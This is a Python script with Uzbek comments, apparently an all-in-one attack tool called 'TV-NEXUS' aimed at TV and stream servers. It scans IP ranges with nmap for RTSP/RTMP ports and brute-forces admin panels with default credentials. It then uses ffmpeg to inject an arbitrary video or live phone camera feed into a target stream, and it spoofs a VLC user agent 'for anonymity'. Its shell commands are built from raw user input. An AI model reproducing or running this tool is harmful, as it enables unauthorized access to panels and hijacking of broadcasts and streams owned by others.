import os
import subprocess
import requests
import time
from colorama import Fore, Style, init

# Rangli interfeys uchun
init(autoreset=True)

def banner():
    print(Fore.CYAN + """
    ###########################################
    #       TV-NEXUS: ALL-IN-ONE STREAM       #
    #   Scanner | Brute | Inject | Live       #
    ###########################################
    """ + Style.RESET_ALL)

def scan_network():
    target = input(Fore.YELLOW + "Skaner uchun IP diapazoni (masalan: 192.168.1.0/24): ")
    print(Fore.GREEN + "[*] Ochiq portlar qidirilmoqda (RTSP:554, RTMP:1935, HTTP:8000)...")
    # Nmap orqali ochiq portlarni qidirish
    os.system(f"nmap -p 554,1935,8000,8080 --open {target}")

def brute_force_panel():
    url = input(Fore.YELLOW + "Panel URL manzili (masalan: http://ip:8080): ")
    wordlist = ["admin:admin", "admin:12345", "root:root", "user:user", "guest:guest"]
    
    print(Fore.MAGENTA + "[*] Standart parollar tekshirilmoqda...")
    for cred in wordlist:
        user, pwd = cred.split(':')
        try:
            # Login so'rovi (bu qism panel turiga qarab o'zgarishi mumkin)
            resp = requests.get(url, auth=(user, pwd), timeout=3)
            if resp.status_code == 200:
                print(Fore.GREEN + f"[!] Muvaffaqiyatli! Login: {user} Parol: {pwd}")
                return user, pwd
        except:
            continue
    print(Fore.RED + "[-] Afsuski, standart parollar mos kelmadi.")

def start_stream_engine():
    print(Fore.BLUE + "\n1. Videoni efirga tiqish (Injection)")
    print("2. Kameradan jonli efir (Direct Live)")
    mode = input("Tanlov: ")
    
    target_url = input(Fore.YELLOW + "Target Stream URL (RTMP/RTSP): ")
    
    # Anonimlik uchun User-Agent va Headerlar
    headers = "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) VLC/3.0.12"
    
    if mode == '1':
        file_path = input("Video fayl yo'li: ")
        # Mukammal FFmpeg komandasi: Overlay va Bitrate nazorati bilan
        cmd = (f"ffmpeg -re -i {file_path} -c:v libx264 -preset ultrafast "
               f"-b:v 2500k -maxrate 2500k -bufsize 5000k -pix_fmt yuv420p "
               f"-g 50 -c:a aac -f flv \"{target_url}\"")
    
    elif mode == '2':
        # Termux kamerasini ishlatish (API orqali)
        print(Fore.GREEN + "[*] Jonli efir tayyorlanmoqda...")
        cmd = (f"ffmpeg -f android_camera -i 0:0 -c:v libx264 -preset ultrafast "
               f"-f flv \"{target_url}\"")

    print(Fore.RED + "[!] Hujum boshlandi... To'xtatish uchun CTRL+C bosing.")
    os.system(cmd)

def main_menu():
    while True:
        os.system('clear')
        banner()
        print("1. IP Skaner (TV portlarni topish)")
        print("2. Panel Brute Force (Admin kirish)")
        print("3. Stream Injector (Video yuborish/Live)")
        print("4. Chiqish")
        
        choice = input(Fore.YELLOW + "\nBuyruqni tanlang: ")
        
        if choice == '1':
            scan_network()
            input("\nDavom etish uchun Enter...")
        elif choice == '2':
            brute_force_panel()
            input("\nDavom etish uchun Enter...")
        elif choice == '3':
            start_stream_engine()
        elif choice == '4':
            break

if __name__ == "__main__":
    main_menu()
